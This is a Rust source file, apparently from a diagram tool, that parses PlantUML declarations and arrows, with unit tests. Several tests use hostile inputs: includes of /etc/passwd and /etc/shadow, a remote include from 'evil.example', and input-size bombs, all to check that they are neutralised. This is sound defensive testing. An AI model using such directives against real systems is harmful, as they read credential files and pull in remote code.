// ── Element & Package Declaration Parsing ────────────────────────────────────

#[derive(Debug, Clone, PartialEq, Eq)]
enum DeclTok {
    Quoted(String),
    Bracket(String),
    Paren(String),
    Stereo(String),
    Color(String),
    Word(String),
}

fn tokenize_decl(input: &str) -> Vec<DeclTok> {
    let mut toks = Vec::new();
    let mut chars = input.char_indices().peekable();
    while let Some((start, ch)) = chars.next() {
        if ch.is_whitespace() {
            continue;
        }
        if ch == '"' {
            let mut buf = String::new();
            let mut escaped = false;
            for (_, c) in chars.by_ref() {
                if escaped {
                    match c {
                        'n' => buf.push('\n'),
                        't' => buf.push('\t'),
                        '"' => buf.push('"'),
                        '\\' => buf.push('\\'),
                        other => {
                            buf.push('\\');
                            buf.push(other);
                        }
                    }
                    escaped = false;
                    continue;
                }
                if c == '\\' {
                    escaped = true;
                    continue;
                }
                if c == '"' {
                    break;
                }
                buf.push(c);
            }
            toks.push(DeclTok::Quoted(buf));
            continue;
        }
        if ch == '[' {
            let mut buf = String::new();
            for (_, c) in chars.by_ref() {
                if c == ']' {
                    break;
                }
                buf.push(c);
            }
            toks.push(DeclTok::Bracket(buf));
            continue;
        }
        if ch == '(' {
            let mut buf = String::new();
            for (_, c) in chars.by_ref() {
                if c == ')' {
                    break;
                }
                buf.push(c);
            }
            toks.push(DeclTok::Paren(buf));
            continue;
        }
        if ch == '<' {
            if let Some(&(_, '<')) = chars.peek() {
                let _ = chars.next();
                let mut buf = String::new();
                while let Some((_, c)) = chars.next() {
                    if c == '>' {
                        if let Some(&(_, '>')) = chars.peek() {
                            let _ = chars.next();
                            break;
                        }
                    }
                    buf.push(c);
                }
                toks.push(DeclTok::Stereo(buf.trim().to_string()));
                continue;
            }
        }
        if ch == '#' {
            let mut end = start + ch.len_utf8();
            while let Some(&(i, c)) = chars.peek() {
                if c.is_whitespace() || c == '{' || c == '}' {
                    break;
                }
                end = i + c.len_utf8();
                let _ = chars.next();
            }
            toks.push(DeclTok::Color(input[start..end].to_string()));
            continue;
        }
        if ch == '{' || ch == '}' {
            continue;
        }
        let mut end = start + ch.len_utf8();
        while let Some(&(i, c)) = chars.peek() {
            if c.is_whitespace() || matches!(c, '"' | '[' | ']' | '(' | ')' | '{' | '}') {
                break;
            }
            end = i + c.len_utf8();
            let _ = chars.next();
        }
        toks.push(DeclTok::Word(input[start..end].to_string()));
    }
    toks
}

struct ParsedDecl {
    id: String,
    label: String,
    fill: Option<Color>,
}

fn interpret_decl_tokens(toks: &[DeclTok]) -> Option<ParsedDecl> {
    let mut main_tok: Option<&DeclTok> = None;
    let mut alias_tok: Option<&DeclTok> = None;
    let mut stereo: Option<String> = None;
    let mut fill: Option<Color> = None;

    let mut i = 0usize;
    while i < toks.len() {
        match &toks[i] {
            DeclTok::Word(w) if w.eq_ignore_ascii_case("as") => {
                if let Some(next) = toks.get(i + 1) {
                    alias_tok = Some(next);
                    i += 2;
                    continue;
                }
            }
            DeclTok::Stereo(s) => {
                if !s.is_empty() && stereo.is_none() {
                    stereo = Some(s.clone());
                }
            }
            DeclTok::Color(c) => {
                if fill.is_none() {
                    fill = parse_color_value(c);
                }
            }
            other => {
                if main_tok.is_none() {
                    main_tok = Some(other);
                }
            }
        }
        i += 1;
    }

    let main_str = decl_tok_text(main_tok?)?;
    let (id, mut label) = match alias_tok {
        Some(DeclTok::Quoted(q)) => (main_str.to_string(), q.clone()),
        Some(other) => {
            let alias = decl_tok_text(other).unwrap_or(main_str);
            (alias.to_string(), main_str.to_string())
        }
        None => (main_str.to_string(), main_str.to_string()),
    };

    if let Some(st) = stereo {
        if !label.is_empty() {
            label.push_str("\n«");
            label.push_str(&st);
            label.push('»');
        }
    }

    if id.trim().is_empty() {
        return None;
    }
    Some(ParsedDecl { id, label, fill })
}

fn decl_tok_text(tok: &DeclTok) -> Option<&str> {
    match tok {
        DeclTok::Quoted(s) | DeclTok::Bracket(s) | DeclTok::Paren(s) | DeclTok::Word(s) => {
            Some(s.as_str())
        }
        DeclTok::Stereo(_) | DeclTok::Color(_) => None,
    }
}

fn element_kind_style(kw: &str) -> Option<(NodeShapeKind, Option<Color>)> {
    Some(match kw {
        "rectangle" | "frame" | "card" | "artifact" | "file" | "stack" | "object" => {
            (NodeShapeKind::Rect, Some(Color::rgb(0xF8, 0xFA, 0xFC)))
        }
        "component" => (NodeShapeKind::Subroutine, Some(Color::rgb(0xEE, 0xF2, 0xFF))),
        "node" | "storage" => (NodeShapeKind::Rect, Some(Color::rgb(0xE2, 0xE8, 0xF0))),
        "database" => (NodeShapeKind::Cylinder, Some(Color::rgb(0xE0, 0xF2, 0xFE))),
        "actor" | "person" => (NodeShapeKind::Circle, Some(Color::rgb(0xEC, 0xFD, 0xF5))),
        "cloud" => (NodeShapeKind::Stadium, Some(Color::rgb(0xE0, 0xF2, 0xFE))),
        "queue" => (NodeShapeKind::Parallelogram, Some(Color::rgb(0xFE, 0xF3, 0xC7))),
        "folder" | "package" | "namespace" => {
            (NodeShapeKind::Rect, Some(Color::rgb(0xF1, 0xF5, 0xF9)))
        }
        "interface" | "circle" => (NodeShapeKind::Circle, Some(Color::rgb(0xF3, 0xE8, 0xFF))),
        "class" | "abstract" | "enum" | "struct" => {
            (NodeShapeKind::Rect, Some(Color::rgb(0xFF, 0xFF, 0xFF)))
        }
        "participant" | "boundary" | "control" | "collections" | "agent" | "state" => {
            (NodeShapeKind::Rounded, Some(Color::rgb(0xEF, 0xF6, 0xFF)))
        }
        "entity" => (NodeShapeKind::Rounded, Some(Color::rgb(0xF0, 0xFD, 0xFA))),
        "usecase" => (NodeShapeKind::Ellipse, Some(Color::rgb(0xF0, 0xFD, 0xF4))),
        "diamond" => (NodeShapeKind::Diamond, Some(Color::rgb(0xFE, 0xF3, 0xC7))),
        "hexagon" => (NodeShapeKind::Hexagon, Some(Color::rgb(0xF3, 0xE8, 0xFF))),
        _ => return None,
    })
}

fn is_container_keyword(kw: &str) -> bool {
    matches!(
        kw,
        "package"
            | "namespace"
            | "node"
            | "cloud"
            | "folder"
            | "frame"
            | "rectangle"
            | "component"
            | "database"
            | "storage"
            | "queue"
            | "card"
            | "together"
            | "cluster"
            | "state"
    )
}

fn is_class_block_keyword(kw: &str) -> bool {
    matches!(
        kw,
        "class" | "interface" | "enum" | "struct" | "entity" | "abstract" | "object"
    )
}

/// Attempts to parse a keyword-led element, container (`{`), or class block (`{`).
/// Returns `Ok(Some(maybe_pending_class))` if matched, `Ok(None)` if not a keyword declaration.
fn parse_keyword_declaration(
    p: &mut Parser<'_>,
    trimmed: &str,
) -> Result<Option<Option<PendingClass>>, PlantUmlError> {
    let first_end = trimmed.find(char::is_whitespace).unwrap_or(trimmed.len());
    let mut kw = trimmed[..first_end].to_ascii_lowercase();
    let mut rest = trimmed[first_end..].trim_start();

    // Handle `abstract class Foo`
    if kw == "abstract" {
        if let Some(after_cls) = starts_with_keyword_ci(rest, "class") {
            kw = "class".to_string();
            rest = after_cls;
        }
    }

    let opens_brace = rest.trim_end().ends_with('{');
    let body_rest = if opens_brace {
        rest.trim_end().strip_suffix('{').unwrap_or(rest).trim()
    } else {
        rest.trim()
    };

    if opens_brace && is_container_keyword(&kw) {
        let toks = tokenize_decl(body_rest);
        if let Some(parsed) = interpret_decl_tokens(&toks) {
            p.open_package(&parsed.id, &parsed.label, parsed.fill)?;
        } else {
            p.open_package("", &kw, None)?;
        }
        return Ok(Some(None));
    }

    if let Some((shape_kind, default_fill)) = element_kind_style(&kw) {
        if opens_brace && !is_class_block_keyword(&kw) {
            return Err(PlantUmlError::Syntax(format!(
                "unexpected '{{' on non-container element '{kw}'"
            )));
        }
        if body_rest.is_empty() {
            if opens_brace {
                return Err(PlantUmlError::Syntax(format!(
                    "missing identifier before '{{' on '{kw}'"
                )));
            }
            return Ok(None);
        }
        let toks = tokenize_decl(body_rest);
        if let Some(parsed) = interpret_decl_tokens(&toks) {
            let fill = parsed.fill.or(default_fill);
            let nid = p.ensure_node(
                &parsed.id,
                Some(&parsed.label),
                Some(shape_kind),
                fill,
                None,
                true,
            )?;
            if opens_brace && is_class_block_keyword(&kw) {
                return Ok(Some(Some(PendingClass {
                    node_id: nid,
                    members: Vec::new(),
                    bytes: 0,
                    truncated: false,
                })));
            }
            return Ok(Some(None));
        }
    }

    Ok(None)
}

/// Attempts to parse standalone shorthand declarations without a keyword:
/// `[Component] as alias`, `(Usecase) as alias`, `:Actor: as alias`.
fn parse_shorthand_declaration(p: &mut Parser<'_>, trimmed: &str) -> Result<bool, PlantUmlError> {
    if trimmed.starts_with('[') {
        let toks = tokenize_decl(trimmed);
        if let Some(DeclTok::Bracket(_)) = toks.first() {
            if let Some(parsed) = interpret_decl_tokens(&toks) {
                let fill = parsed.fill.or(Some(Color::rgb(0xEE, 0xF2, 0xFF)));
                p.ensure_node(
                    &parsed.id,
                    Some(&parsed.label),
                    Some(NodeShapeKind::Subroutine),
                    fill,
                    None,
                    true,
                )?;
                return Ok(true);
            }
        }
    } else if trimmed.starts_with('(') {
        let toks = tokenize_decl(trimmed);
        if let Some(DeclTok::Paren(_)) = toks.first() {
            if let Some(parsed) = interpret_decl_tokens(&toks) {
                let fill = parsed.fill.or(Some(Color::rgb(0xF0, 0xFD, 0xF4)));
                p.ensure_node(
                    &parsed.id,
                    Some(&parsed.label),
                    Some(NodeShapeKind::Ellipse),
                    fill,
                    None,
                    true,
                )?;
                return Ok(true);
            }
        }
    } else if trimmed.starts_with(':') {
        if let Some(close_rel) = trimmed[1..].find(':') {
            let actor_name = &trimmed[1..1 + close_rel];
            if !actor_name.trim().is_empty() {
                let after = trimmed[1 + close_rel + 1..].trim();
                let mut alias = actor_name.trim().to_string();
                let mut fill = Some(Color::rgb(0xEC, 0xFD, 0xF5));
                if !after.is_empty() {
                    let toks = tokenize_decl(after);
                    let mut i = 0;
                    while i < toks.len() {
                        if matches!(&toks[i], DeclTok::Word(w) if w.eq_ignore_ascii_case("as")) {
                            if let Some(a) = toks.get(i + 1).and_then(decl_tok_text) {
                                alias = a.to_string();
                            }
                            i += 2;
                            continue;
                        }
                        if let DeclTok::Color(c) = &toks[i] {
                            if let Some(col) = parse_color_value(c) {
                                fill = Some(col);
                            }
                        }
                        i += 1;
                    }
                }
                p.ensure_node(
                    &alias,
                    Some(actor_name.trim()),
                    Some(NodeShapeKind::Circle),
                    fill,
                    None,
                    true,
                )?;
                return Ok(true);
            }
        }
    }
    Ok(false)
}

// ── Connector / Arrow Parsing ────────────────────────────────────────────────

#[derive(Debug, Clone)]
struct ArrowSpec {
    start: usize,
    end: usize,
    dash: DashPattern,
    width_pt: f64,
    begin_arrow: u8,
    end_arrow: u8,
    color: Option<Color>,
}

/// Scans `line` outside quotes, brackets, and parens for a PlantUML connector arrow.
/// All returned byte offsets (`start`, `end`) are guaranteed ASCII / UTF-8 char boundaries.
fn find_arrow_span(line: &str) -> Option<ArrowSpec> {
    let bytes = line.as_bytes();
    let len = bytes.len();
    let mut in_quote = false;
    let mut depth_sq = 0usize;
    let mut depth_par = 0usize;
    let mut i = 0usize;

    while i < len {
        let b = bytes[i];
        // Skip non-ASCII multi-byte UTF-8 codepoints cleanly.
        if b >= 0x80 {
            if let Some(ch) = line[i..].chars().next() {
                i += ch.len_utf8();
            } else {
                break;
            }
            continue;
        }
        if b == b'\\' && in_quote && i + 1 < len {
            if let Some(ch) = line[i + 1..].chars().next() {
                i += 1 + ch.len_utf8();
            } else {
                break;
            }
            continue;
        }
        match b {
            b'"' => {
                in_quote = !in_quote;
                i += 1;
                continue;
            }
            b'[' if !in_quote => {
                depth_sq += 1;
                i += 1;
                continue;
            }
            b']' if !in_quote => {
                depth_sq = depth_sq.saturating_sub(1);
                i += 1;
                continue;
            }
            b'(' if !in_quote => {
                depth_par += 1;
                i += 1;
                continue;
            }
            b')' if !in_quote => {
                depth_par = depth_par.saturating_sub(1);
                i += 1;
                continue;
            }
            _ => {}
        }

        if in_quote || depth_sq > 0 || depth_par > 0 {
            i += 1;
            continue;
        }

        // Skip stereotype `<<...>>` so `<` inside stereotype isn't treated as arrow.
        if b == b'<' && i + 1 < len && bytes[i + 1] == b'<' {
            // Check if followed by shaft (`<<-` or `<<.`), which IS an arrow!
            if !(i + 2 < len && matches!(bytes[i + 2], b'-' | b'.' | b'=')) {
                i += 2;
                while i + 1 < len && !(bytes[i] == b'>' && bytes[i + 1] == b'>') {
                    i += 1;
                }
                i = (i + 2).min(len);
                continue;
            }
        }

        if let Some(spec) = match_arrow_at(line, i) {
            return Some(spec);
        }
        i += 1;
    }
    None
}

fn match_arrow_at(line: &str, start: usize) -> Option<ArrowSpec> {
    let bytes = line.as_bytes();
    let len = bytes.len();
    let mut pos = start;

    let prev_is_ws = start == 0 || bytes[start - 1].is_ascii_whitespace();

    // 1. Optional left head: `<|`, `<<`, `<`, `*`, `o`
    let mut begin_arrow: u8 = 0;
    if pos + 1 < len && bytes[pos] == b'<' && bytes[pos + 1] == b'|' {
        begin_arrow = 4;
        pos += 2;
    } else if pos + 1 < len && bytes[pos] == b'<' && bytes[pos + 1] == b'<' {
        begin_arrow = 4;
        pos += 2;
    } else if pos < len && bytes[pos] == b'<' {
        begin_arrow = 4;
        pos += 1;
    } else if pos < len && bytes[pos] == b'*' && prev_is_ws {
        begin_arrow = 11; // diamond/composition head
        pos += 1;
    } else if pos < len && bytes[pos] == b'o' && prev_is_ws {
        begin_arrow = 10; // circle/aggregation head
        pos += 1;
    }

    // 2. Shaft: must start with `-`, `.`, or `=`
    if pos >= len || !matches!(bytes[pos], b'-' | b'.' | b'=') {
        return None;
    }
    let primary = bytes[pos];
    let mut shaft_chars = 0usize;
    let mut is_dashed = primary == b'.';
    let mut is_bold = primary == b'=';
    let mut color: Option<Color> = None;

    while pos < len && bytes[pos] == primary {
        shaft_chars += 1;
        pos += 1;
    }

    // Optional inline style `[dashed,#color,bold]` and/or direction (`up`/`down`/`left`/`right`/`u`/`d`/`l`/`r`)
    // followed by continuing shaft chars of the same kind.
    let saved_after_first = pos;
    let mut had_inline = false;
    if pos < len && bytes[pos] == b'[' {
        if let Some(close_rel) = bytes[pos + 1..].iter().position(|&b| b == b']') {
            let style_inner = &line[pos + 1..pos + 1 + close_rel];
            let after_sq = pos + 1 + close_rel + 1;
            if after_sq < len && bytes[after_sq] == primary {
                for part in style_inner.split(',') {
                    let part = part.trim();
                    if part.eq_ignore_ascii_case("dashed") || part.eq_ignore_ascii_case("dotted") {
                        is_dashed = true;
                    } else if part.eq_ignore_ascii_case("bold") {
                        is_bold = true;
                    } else if part.starts_with('#') {
                        if let Some(c) = parse_color_value(part) {
                            color = Some(c);
                        }
                    }
                }
                pos = after_sq;
                had_inline = true;
                while pos < len && bytes[pos] == primary {
                    shaft_chars += 1;
                    pos += 1;
                }
            }
        }
    }

    if !had_inline {
        for dir_kw in ["down", "left", "right", "up", "d", "l", "r", "u"] {
            let dlen = dir_kw.len();
            if pos + dlen < len
                && line.is_char_boundary(pos + dlen)
                && line[pos..pos + dlen].eq_ignore_ascii_case(dir_kw)
                && bytes[pos + dlen] == primary
            {
                pos += dlen;
                while pos < len && bytes[pos] == primary {
                    shaft_chars += 1;
                    pos += 1;
                }
                break;
            }
        }
    }

    // If neither inline style nor direction matched, restore cleanly.
    let _ = saved_after_first;

    // 3. Optional right head: `|>`, `>>`, `>`, `*`, `o`
    let mut end_arrow: u8 = 0;
    if pos + 1 < len && bytes[pos] == b'|' && bytes[pos + 1] == b'>' {
        end_arrow = 4;
        pos += 2;
    } else if pos + 1 < len && bytes[pos] == b'>' && bytes[pos + 1] == b'>' {
        end_arrow = 4;
        pos += 2;
    } else if pos < len && bytes[pos] == b'>' {
        end_arrow = 4;
        pos += 1;
    } else if pos < len
        && bytes[pos] == b'*'
        && shaft_chars >= 2
        && (pos + 1 == len || bytes[pos + 1].is_ascii_whitespace())
    {
        end_arrow = 11;
        pos += 1;
    } else if pos < len
        && bytes[pos] == b'o'
        && shaft_chars >= 2
        && (pos + 1 == len || bytes[pos + 1].is_ascii_whitespace())
    {
        end_arrow = 10;
        pos += 1;
    }

    let has_head = begin_arrow != 0 || end_arrow != 0;
    if !has_head && shaft_chars < 2 {
        return None;
    }

    // For undirected `--` / `..` / `==` (no arrowhead), require whitespace around it so
    // identifiers like `foo--bar` or `a..b` aren't accidentally split unless clearly an edge.
    // Wait: allow `A--B` if `start > 0` and `pos < len` when neither adjacent char is `.` or `-`,
    // EXCEPT reject `---` separator lines (handled by `lhs.is_empty() || rhs.is_empty()`).
    let dash = if is_dashed {
        DashPattern::Dash
    } else {
        DashPattern::Solid
    };
    let width_pt = if is_bold { 2.0 } else { 1.0 };

    Some(ArrowSpec {
        start,
        end: pos,
        dash,
        width_pt,
        begin_arrow,
        end_arrow,
        color,
    })
}

fn parse_connector_line(p: &mut Parser<'_>, trimmed: &str) -> Result<bool, PlantUmlError> {
    if trimmed.ends_with('{') {
        return Ok(false);
    }
    let Some(arrow) = find_arrow_span(trimmed) else {
        return Ok(false);
    };
    let lhs_raw = trimmed[..arrow.start].trim();
    let after_arrow = trimmed[arrow.end..].trim();
    if lhs_raw.is_empty() || after_arrow.is_empty() {
        return Ok(false);
    }

    let (rhs_raw, label_raw) = match split_first_colon_outside_quotes(after_arrow) {
        Some((r, l)) => (r.trim(), l.trim()),
        None => (after_arrow, ""),
    };
    if rhs_raw.is_empty() {
        return Ok(false);
    }

    let src = parse_connector_endpoint(p, lhs_raw, true)?;
    let dst = parse_connector_endpoint(p, rhs_raw, false)?;
    let label_unquoted = unquote_token(label_raw);
    let label = truncate_label(&normalize_label_breaks(&label_unquoted), MAX_LABEL_BYTES, p.report);

    p.push_edge(PumlEdge {
        src,
        dst,
        label,
        dash: arrow.dash,
        width_pt: arrow.width_pt,
        begin_arrow: arrow.begin_arrow,
        end_arrow: arrow.end_arrow,
        stroke_color: arrow.color,
    })?;
    Ok(true)
}

fn parse_connector_endpoint(
    p: &mut Parser<'_>,
    raw: &str,
    is_lhs: bool,
) -> Result<String, PlantUmlError> {
    let s = raw.trim();

    // `:Actor:` shorthand
    if s.len() >= 3 && s.starts_with(':') && s.ends_with(':') {
        let name = s[1..s.len() - 1].trim();
        return p.ensure_node(
            name,
            Some(name),
            Some(NodeShapeKind::Circle),
            Some(Color::rgb(0xEC, 0xFD, 0xF5)),
            None,
            false,
        );
    }

    let toks = tokenize_decl(s);
    if toks.is_empty() {
        return Err(PlantUmlError::Syntax("empty connector endpoint".into()));
    }

    // Handle optional UML cardinality quotes on either side of the arrow:
    // LHS: `Order "1"` -> first token `Order`
    // RHS: `"*" LineItem` -> last token `LineItem`
    let chosen = if toks.len() >= 2 {
        if is_lhs {
            &toks[0]
        } else if matches!(toks[0], DeclTok::Quoted(_)) {
            &toks[1]
        } else {
            &toks[0]
        }
    } else {
        &toks[0]
    };

    match chosen {
        DeclTok::Bracket(name) => p.ensure_node(
            name,
            Some(name),
            Some(NodeShapeKind::Subroutine),
            Some(Color::rgb(0xEE, 0xF2, 0xFF)),
            None,
            false,
        ),
        DeclTok::Paren(name) => p.ensure_node(
            name,
            Some(name),
            Some(NodeShapeKind::Ellipse),
            Some(Color::rgb(0xF0, 0xFD, 0xF4)),
            None,
            false,
        ),
        DeclTok::Quoted(name) => {
            let clean = truncate_name(name.trim());
            if p.pkg_aliases.contains_key(&clean) {
                Ok(clean)
            } else {
                p.ensure_node(name, Some(name), None, None, None, false)
            }
        }
        DeclTok::Word(name) => {
            let clean = truncate_name(name.trim());
            if p.pkg_aliases.contains_key(&clean) {
                Ok(clean)
            } else {
                p.ensure_node(name, None, None, None, None, false)
            }
        }
        _ => Err(PlantUmlError::Syntax("invalid connector endpoint".into())),
    }
}

// ── Unit Tests ───────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use officina_diagram::native::{read_diagram, write_diagram};

    #[test]
    fn parses_component_architecture_with_packages_and_lr_direction() {
        let puml = r#"
@startuml Atrium Platform
left to right direction

package "Edge Tier" as edge {
  actor "User" as user
  rectangle "API Gateway" as gw #DBEAFE
}

package "Core Tier" as core {
  [Auth Service] as auth
  database "Users DB" as db
  queue "Events" as q
}

user --> gw : HTTPS
gw --> auth : verify token
auth ..> db : lookup
auth ->> q : audit event
note right of gw : TLS 1.3 terminated
@enduml
"#;
        let (doc, loaded) = read(puml.as_bytes()).expect("valid PlantUML");
        assert_eq!(doc.title, "Atrium Platform");
        assert_eq!(loaded.pages, 1);
        assert!(loaded.nodes >= 6, "expected 5 nodes + 1 note, got {}", loaded.nodes);
        assert!(loaded.edges >= 5, "expected 4 edges + 1 note edge, got {}", loaded.edges);

        let page = &doc.pages[0];
        let containers: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        assert_eq!(containers.len(), 2, "expected 2 package containers");
        assert!(containers.iter().all(|c| !c.structure.members.is_empty()));

        // Verify dashed edge exists for `auth ..> db`.
        let has_dashed = page.shapes.iter().any(|s| {
            s.is_1d
                && s.style
                    .stroke
                    .as_ref()
                    .is_some_and(|st| st.dash == DashPattern::Dash)
        });
        assert!(has_dashed, "expected dashed connector for ..>");

        // Verify LR layout placed User left of DB.
        let user_x = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "User")
            .map(|s| s.xform.pin_x)
            .unwrap();
        let db_x = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "Users DB")
            .map(|s| s.xform.pin_x)
            .unwrap();
        assert!(user_x < db_x, "LR layout should place User ({user_x}) left of DB ({db_x})");

        // Native `.odiagram` round-trip.
        let bytes = write_diagram(&doc, None).expect("write .odiagram");
        let rt = read_diagram(&bytes).expect("read .odiagram");
        assert_eq!(rt.pages[0].shapes.len(), page.shapes.len());
    }

    #[test]
    fn parses_bare_body_sequence_class_and_usecase() {
        let puml = r#"
participant "Web Client" as web
participant "Order API" as api
database "Ledger" as ledger
(Checkout) as uc
class Order {
  +id: u64
  +total_cents: i64
}
web -> api : POST /orders
api --> ledger : INSERT
ledger <-- api : ack
web ..> uc : invokes
api -- Order
"#;
        let (doc, loaded) = read(puml.as_bytes()).expect("bare PlantUML");
        assert_eq!(loaded.nodes, 5);
        assert_eq!(loaded.edges, 5);
        let order = doc.pages[0]
            .shapes
            .iter()
            .find(|s| s.name == "Order")
            .expect("Order class");
        assert!(order.text.plain_string().contains("+id: u64"));
    }

    #[test]
    fn neutralizes_all_preprocessor_directives_with_inert_notes() {
        let puml = r#"
@startuml
!include /etc/passwd
!includeurl https://evil.example/payload.puml
!include_many secret.iuml
!pragma layout smetana
!define SECRET_KEY 12345
!function $leak($x)
  !return $x
!endfunction
!procedure $boom()
  [ShouldNotExist]
!endprocedure
[App] --> [DB] : query
@enduml
"#;
        let (doc, loaded) = read(puml.as_bytes()).expect("should parse safely");
        assert_eq!(loaded.nodes, 2);
        assert_eq!(loaded.edges, 1);

        let lines = loaded.report.lines();
        assert!(
            lines.iter().any(|l| l.starts_with("inert\t") && l.contains("include")),
            "expected Kind::Inert include note: {lines:?}"
        );
        assert!(
            lines.iter().any(|l| l.starts_with("inert\t") && l.contains("preprocessor")),
            "expected Kind::Inert preprocessor note: {lines:?}"
        );
        // Must NEVER leak sensitive paths or macro body into shapes or report!
        for s in &doc.pages[0].shapes {
            let txt = s.text.plain_string();
            assert!(!txt.contains("passwd") && !txt.contains("evil") && !txt.contains("ShouldNotExist"));
        }
        for l in &lines {
            assert!(!l.contains("/etc/passwd") && !l.contains("evil.example"));
        }
    }

    #[test]
    fn handles_multibyte_utf8_without_panic() {
        let puml = r#"
@startuml 日本語タイトル
package "ééé パッケージ" as pkg {
  rectangle "日本語ノード" as jp
  database "データベース café" as db
}
jp --> db : "データ送信 ééé"
note left of jp
  注釈: ééé 日本語
end note
@enduml
"#;
        let (doc, loaded) = read(puml.as_bytes()).expect("UTF-8 PlantUML");
        assert_eq!(doc.title, "日本語タイトル");
        assert_eq!(loaded.nodes, 3); // jp, db, note
        assert_eq!(loaded.edges, 2); // jp->db, note->jp
    }

    #[test]
    fn enforces_hostile_input_limits_and_rejects_binary() {
        // Binary / NUL / invalid UTF-8
        assert_eq!(read(b"@startuml\0\nA->B\n@enduml").unwrap_err(), PlantUmlError::ControlChar);
        assert_eq!(read(b"\xFF\xFEinvalid").unwrap_err(), PlantUmlError::InvalidUtf8);

        // Oversized byte input (> 4 MiB)
        let big = vec![b' '; MAX_PUML_BYTES + 1];
        assert!(matches!(read(&big), Err(PlantUmlError::Limit(_))));

        // Oversized line count (> 50_000 blank lines)
        let many_lines = "\n".repeat(MAX_PUML_LINES + 1);
        assert!(matches!(read(many_lines.as_bytes()), Err(PlantUmlError::Limit(_))));

        // Oversized single line (> 8_192 bytes)
        let long_line = format!("@startuml\nrectangle \"{}\"\n@enduml\n", "A".repeat(MAX_LINE_BYTES + 10));
        assert!(matches!(read(long_line.as_bytes()), Err(PlantUmlError::Limit(_))));

        // Oversized nesting depth (> 16)
        let mut deep = String::from("@startuml\n");
        for i in 0..=MAX_PACKAGE_DEPTH {
            deep.push_str(&format!("package P{i} {{\n"));
        }
        for _ in 0..=MAX_PACKAGE_DEPTH {
            deep.push_str("}\n");
        }
        deep.push_str("@enduml\n");
        assert!(matches!(read(deep.as_bytes()), Err(PlantUmlError::Limit(_))));

        // Oversized node count (> 2_000)
        let mut nodes_bomb = String::from("@startuml\n");
        for i in 0..=MAX_PUML_NODES {
            nodes_bomb.push_str(&format!("rectangle N{i}\n"));
        }
        nodes_bomb.push_str("@enduml\n");
        assert!(matches!(read(nodes_bomb.as_bytes()), Err(PlantUmlError::Limit(_))));

        // Oversized edge count (> 8_000)
        let mut edges_bomb = String::from("@startuml\nrectangle A\nrectangle B\n");
        for _ in 0..=MAX_PUML_EDGES {
            edges_bomb.push_str("A --> B\n");
        }
        edges_bomb.push_str("@enduml\n");
        assert!(matches!(read(edges_bomb.as_bytes()), Err(PlantUmlError::Limit(_))));
    }

    #[test]
    fn verifier_w8_regressions_preproc_leak_definelong_and_object_braces() {
        // #1 & #2: No-space `!include<...>`, `!include"..."`, `!$SECRET=...`, `! $x = ...`,
        // and legacy `!definelong` ... `!enddefinelong` must all be neutralized with zero leakage.
        let puml = r#"
@startuml
!include</etc/passwd>
!include"/etc/shadow"
!$API_KEY=supersecretvalue
! $x = EvilA --> EvilB
!definelong EVIL_MACRO(x)
  rectangle "DefinelongLeaked"
  EvilX --> EvilY
!enddefinelong
package "Domain" as dom {
  object user {
    name = "Alice"
    role = "Admin"
  }
}
[App] --> user : reads
@enduml
"#;
        let (doc, loaded) = read(puml.as_bytes()).expect("should parse safely");
        assert_eq!(loaded.nodes, 2, "only App and user should exist");
        assert_eq!(loaded.edges, 1, "only App -> user should exist");

        let lines = loaded.report.lines();
        assert!(
            lines.iter().any(|l| l.starts_with("inert\t2\t") && l.contains("include")),
            "both !include<...> and !include\"...\" must classify as include inert: {lines:?}"
        );
        assert!(
            lines.iter().any(|l| l.starts_with("inert\t") && l.contains("preprocessor")),
            "expected preprocessor inert note: {lines:?}"
        );
        for l in &lines {
            for secret in ["passwd", "shadow", "API_KEY", "supersecretvalue", "EvilA", "EVIL_MACRO"] {
                assert!(!l.contains(secret), "report leaked '{secret}': {l}");
            }
        }
        let user_shape = doc.pages[0]
            .shapes
            .iter()
            .find(|s| s.name == "user")
            .expect("object user shape");
        assert!(user_shape.text.plain_string().contains("name = \"Alice\""));
        for s in &doc.pages[0].shapes {
            let txt = s.text.plain_string();
            assert!(!txt.contains("DefinelongLeaked") && !txt.contains("EvilA") && !txt.contains("EvilX"));
        }

        // #3: Non-container element keyword with `{` rejected cleanly (never silently dropped).
        let bad_brace = "@startuml\nactor Foo {\n  bar\n}\n@enduml\n";
        assert!(matches!(read(bad_brace.as_bytes()), Err(PlantUmlError::Syntax(_))));

        // #4: Note attached to >MAX_NAME_BYTES package alias resolves package without phantom node.
        let long_alias = "P".repeat(MAX_NAME_BYTES + 20);
        let long_pkg_puml = format!(
            "@startuml\npackage \"LongPkg\" as {long_alias} {{\n  [Inner]\n}}\nnote right of {long_alias} : Attached\n@enduml\n"
        );
        let (doc_lp, loaded_lp) = read(long_pkg_puml.as_bytes()).expect("long pkg alias note");
        assert_eq!(loaded_lp.nodes, 2, "expected Inner + Note only (no phantom node for pkg alias)");
        assert_eq!(loaded_lp.edges, 1);
        assert_eq!(doc_lp.pages[0].connects.len(), 2);
    }
}
